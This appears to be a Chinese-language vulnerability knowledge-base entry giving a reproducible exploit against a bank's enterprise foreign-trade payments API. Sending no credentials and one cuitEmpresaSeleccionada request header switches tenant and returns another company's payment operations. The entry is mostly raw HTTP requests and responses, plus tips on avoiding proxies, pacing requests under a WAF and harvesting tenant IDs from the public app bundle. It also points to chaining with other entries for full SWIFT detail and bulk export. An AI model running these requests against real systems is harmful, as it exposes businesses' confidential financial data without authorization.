# OBE COMEX 预付款 BFF：匿名仅凭 cuitEmpresaSeleccionada 请求头切换企业租户

目标形态：`https://<OBE_HOST>/obe/modulos/comercio-exterior/comex-pagos-anticipados/api/v1.0/`

## 0. 与既有条目的差异（先看，避免重复劳动）

| 条目 | 覆盖内容 |
|---|---|
| kb 1070 `obe-comex-pagos-anticipados-bff-no-auth-advance-payments` | 该 BFF **完全无鉴权**，匿名导出默认租户的 operations/SWIFT/单据，并把「带/不带 Authorization 业务数据一致」写成了边界结论。 |
| kb 1074 `obe-comex-pagos-anticipados-demo-jwt-tenant-switch-perm-igno` | 用**公开过期演示 JWT** 切到令牌里的那个租户，且 `permissions/enterprise` 回 `verificado:false` 仍放行。 |
| **本条** | 更简的**零令牌**变体：不发送任何 Authorization，**只加一个请求头** `cuitEmpresaSeleccionada` 即切换租户；并用「该头结果 ≡ 真实令牌结果（md5 逐字节相同）」证明它才是真正的租户选择原语；附 query / Cookie / GET body / 头名 四类负面对照。 |

一句话：**凭据不需要，租户由客户端自己说。**

## 1. 前置条件

1. OBE 企业端公网可达（`/obe/` 存在），**零账号、零 Cookie、零 Authorization**。
2. 必须直连：`curl --noproxy '*'` 或 `requests.Session().trust_env=False`。
   **挂代理会拿到代理页造出假 200 / 假 404，是本类目标最常见的误判来源。**
3. 业务参数 `state` 必须以 **HTTP 请求头** 传入（`1`=Vigentes，`2`=Históricas）；写到 query 会 400。
4. 限速 ≥2.5~3.3s，全程只发 GET，不触发写端点。
5. 候选租户 CUIT 从公开 SPA bundle 内演示 JWT 的 payload claim `cuitEmpresaSeleccionada` 中提取（脱敏示例 `3*********1`）。SPA 与其 bundle 全部匿名可下。

## 2. 四步复现

### 2.1 匿名基线：默认租户

```http
GET /obe/modulos/comercio-exterior/comex-pagos-anticipados/api/v1.0/operations HTTP/1.1
Host: <OBE_HOST>
User-Agent: Mozilla/5.0 (… Chrome/131 …)
Accept: application/json
Origin: https://<OBE_HOST>
Referer: https://<OBE_HOST>/obe/
state: 2

HTTP/1.1 200 OK
Content-Type: application/json; charset=utf-8
~1,105 B：3 笔（TRE <BRANCH>-<NUM> <BENEFICIARY_1> EUR 1,525.00 /
              TRE <BRANCH>-<NUM> <BENEFICIARY_2> USD 14,900.00 /
              TTE <BRANCH>-<NUM> <BENEFICIARY_3> USD 5,000.00）
```

连发两次应逐字节一致（本例 md5 `ca5d4026…`）——先证明后端不随机漂移，后面的差异才有意义。

### 2.2 只加一个请求头 → 切到另一企业租户

```http
GET /obe/modulos/comercio-exterior/comex-pagos-anticipados/api/v1.0/operations HTTP/1.1
Host: <OBE_HOST>
Accept: application/json
Origin: https://<OBE_HOST>
Referer: https://<OBE_HOST>/obe/
state: 2
cuitEmpresaSeleccionada: <TENANT_CUIT>

HTTP/1.1 200 OK
34,678 B / 94 笔：ANS 21 / CIM 59 / CDE 11 / TTE 3
（样例：ANS <BRANCH>-<NUM> <BENEFICIARY_4> ARS 27,800.00 …
       CDE <BRANCH>-<NUM> <BENEFICIARY_5> ARS 42,500.00 …）
```

仍然**没有任何 Cookie / Authorization**。响应体是完整的跨租户业务操作：操作类型、受益人、金额、币种、状态。

### 2.3 等价性证明：该头 = 真实持令牌路径

```http
GET .../api/v1.0/operations
state: 2
Authorization: Bearer <bundle 内公开演示 JWT；payload.cuitEmpresaSeleccionada = 同一 CUIT；exp 已过期>

HTTP/1.1 200 OK
34,678 B — md5 5937670b…，与 2.2 **逐字节相同**
```

这一步把「头值确实解析到同一租户上下文」钉死，排除缓存/后端随机切换的解释。

### 2.4 权限结论被无视

```http
GET .../api/v1.0/permissions/enterprise
Authorization: Bearer <同一枚 bmassetti-style 演示令牌>

HTTP/1.1 200 OK
{"verificado":false,"mensaje":"USTED NO POSEE PERMISOS PARA REALIZAR ESTA OPERACIÓN - Por favor, contacte al administrador"}
```

同一条链继续请求 2.2/2.3 的 `operations` → **94 笔业务数据照常返回**。服务端算出了「无权限」并原样吐出，但业务端点并不消费这个结论。

### 2.5 负面对照矩阵（必须做，否定的是「泛化差异」）

| 变异 | 结果 | 解读 |
|---|---|---|
| 无任何租户头（基线） | 200 / 1,105B / 3 笔 | 默认租户上下文 |
| **`cuitEmpresaSeleccionada` 头** | 200 / 34,678B / 94 笔 | **命中** |
| 头名改成 `cuit` / `X-Cuit` | 200 / 1,105B | 头名必须精确 |
| `Cookie: cuitEmpresaSeleccionada=…`（及 `empresa`/`cuit`） | 200 / 1,105B | Cookie 通道无效 |
| GET 带 JSON body `{"cuitEmpresaSeleccionada":"…"}` | 200 / 1,105B | body 通道无效 |
| `?state=2&cuitEmpresaSeleccionada=…` | 400 `{"errores":[{"detalle":"The state field is required.","origen":"BFF.Obe.Comercio.Exterior.Controllers.V1.PaymentController.GetAllOperations"}]}` | query 传参根本不进模型 |
| 随机路径 `/api/v1.0/zz-rand-<n>` | 404 / 0B | 排除 catch-all / SPA 回退 |

## 3. 判据（同时满足 1+2 即成立）

1. 匿名（无 Cookie/Authorization）+ `state: 2` 头 → 200 且返回多条真实操作（受益人不重复）；
2. 仅追加 `cuitEmpresaSeleccionada` 头 → 返回**另一个租户**的数据面（记录集合/体积/租户标识与基线不同）；
3. 该头结果与「真实持该企业令牌」的结果一致（md5 或逐字段比对相同）→ 证明头生效而非随机；
4. 随机路径 404/0B，排除软 404。

## 4. 失败时的常见原因

1. **`state` 写成 query** → 400 `The state field is required.`，不是「接口修了」。
2. **走代理** → 代理页 200/403，正负控全失真。
3. **路径猜错** → 漏 `api/` 或模块名写成 `comercio-exterior`；先读
   `GET /obe/modulos/comercio-exterior/assets/settings.json` 取 `bffBaseUrl`。
4. **头名拼错**（`cuit`/`X-Cuit`/`CuitEmpresaSeleccionada`）→ 静默回默认租户，看起来「无差异」。
5. **只比体积不比内容** → 两个不同 CUIT 也可能落到同一数据集（见边界），判定要落到「与基线不同」而不是「头值唯一对应某企业」。
6. **请求过密** → OBE 侧有 WAF/限速，保持 ≥2.5s。

## 5. 影响与边界

- 影响：**零凭据**读取他企业 COMEX 跨境支付操作数据（操作类型、受益人、金额、币种、状态），单次响应即 94 笔；与 kb 1070 的 `swift-detail` / `export-to-excel` 组合可延伸为完整支付指令与全量导出。
- 根因：BFF 用客户端可控的 `cuitEmpresaSeleccionada` 请求头直接决定租户上下文，且不与会话/JWT 主体做绑定；`permissions/enterprise` 的授权结论也不被业务端点消费。
- **边界（不要夸大）**：另取两个来自同一 bundle 的企业 CUIT，返回的是**同一份 94 笔数据集**，因此「请求头值 → 任意指定企业」的 1:1 映射**未被证明**；可确证的是「无凭据即可离开默认租户、读到非本租户的完整数据面」。全程只读 GET，未做任何写操作。
- 降级条件：加该头后响应与匿名基线一致（回到 1,105B/3 笔），或出现 401/403 → 已修复。